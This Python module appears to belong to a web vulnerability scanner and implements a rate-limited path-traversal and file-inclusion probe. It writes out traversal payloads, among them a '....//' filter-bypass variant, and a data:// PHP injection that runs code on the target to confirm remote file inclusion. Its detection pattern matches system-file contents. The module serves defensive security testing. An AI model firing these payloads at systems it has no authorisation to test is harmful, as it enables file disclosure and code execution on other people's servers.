"""Active path-traversal / local-file-inclusion check: put a path to a known
system file into each input and see if that file's contents come back.

Read-only and safe: every probe is a GET that asks the page to read a file the
server already has (never writing, deleting or changing anything). A file whose
name the safety filter blocks, such as /etc/passwd, is never requested; the
proof files below are harmless and just as conclusive. A hit carries the URL and
the snippet that proves it, so it is evidence, not a guess.
"""
from __future__ import annotations

import base64
import re
import secrets

from .findings import Finding
from .xss import _build, _snippet, _targets

# Known-safe files to read as proof. /etc/passwd is deliberately absent: its name
# trips the safety filter, and these prove the same bug.
_FILES = ("proc/version", "etc/os-release", "windows/win.ini")
# depth 0 is an absolute path; the rest climb out of the web folder. "....//"
# survives a filter that strips "../" once.
_PAYLOADS = tuple(
    prefix + f
    for f in _FILES
    for prefix in ("/", "../" * 8, "....//" * 8)
)
# text that only those files contain, so a plain page never matches by accident
_MARKER = re.compile(
    r"Linux version \d|PRETTY_NAME=|root:x:0:0|\[extensions\]|\[fonts\]|16-bit app",
)
# code the shell/PHP must evaluate: the product appears only if our input ran, so
# a page that merely echoes the payload (showing the base64 blob) cannot match
_RFI_OUT = re.compile(r"WSr\d+z")


def _rfi_probe(client, action: str, fields: dict, param: str) -> Finding | None:
    """Try a data:// stream wrapper carrying PHP that prints a computed marker.
    A hit means the input is passed to include/require with remote wrappers on -
    remote file inclusion leading to code execution. Sends one GET."""
    a, b = secrets.randbelow(900) + 100, secrets.randbelow(900) + 100
    php = f'<?php echo "WSr".({a}*{b})."z";?>'.encode()
    payload = "data://text/plain;base64," + base64.b64encode(php).decode()
    url = _build(action, {**fields, param: payload})
    if client.is_risky(url):
        return None
    try:
        body = client.get(url).text
    except Exception:  # off-scope/risky/unreachable
        return None
    if f"WSr{a * b}z" not in body:  # the exact product this probe asked for
        return None
    return Finding(
        "rfi", "critical", "Remote file inclusion (code execution)", url,
        f"The {param} input reaches include/require with remote wrappers enabled: an "
        "injected data:// stream ran PHP and returned its computed output.",
        evidence=_snippet(body, f"WSr{a * b}z"),
    )


def path_traversal_check(client, pages, *, max_requests: int = 40) -> list[Finding]:
    """Probe each GET input across the mapped pages; report inputs that read back
    a system file. Only content the probe newly reveals counts, so a page that
    already mentions one of these markers is not a false alarm."""
    findings: list[Finding] = []
    seen: set[tuple[str, str]] = set()
    sent = 0
    for page_url, response in pages:
        for where, action, fields, param in _targets(page_url, response.text):
            if sent >= max_requests:
                return findings
            key = (action, param)
            if key in seen:
                continue
            seen.add(key)
            if sent >= max_requests:
                return findings
            rfi = _rfi_probe(client, action, fields, param)  # code execution is the worst case
            sent += 1
            if rfi:
                findings.append(rfi)
                continue
            try:
                base = client.get(_build(action, fields)).text
                sent += 1
            except Exception:  # off-scope/risky/unreachable: skip this input
                continue
            if _MARKER.search(base):  # the page says this on its own; no signal here
                continue
            for payload in _PAYLOADS:
                if sent >= max_requests:
                    return findings
                url = _build(action, {**fields, param: payload})
                if client.is_risky(url):
                    continue
                try:
                    body = client.get(url).text
                    sent += 1
                except Exception:
                    continue
                hit = _MARKER.search(body)
                if hit:
                    findings.append(Finding(
                        "traversal", "high", "Path traversal / file inclusion", url,
                        f"The {where} is used to build a file path with no limit, so a crafted "
                        "value reads files outside the web folder (or runs them, if included).",
                        evidence=_snippet(body, hit.group(0)),
                    ))
                    break
    return findings
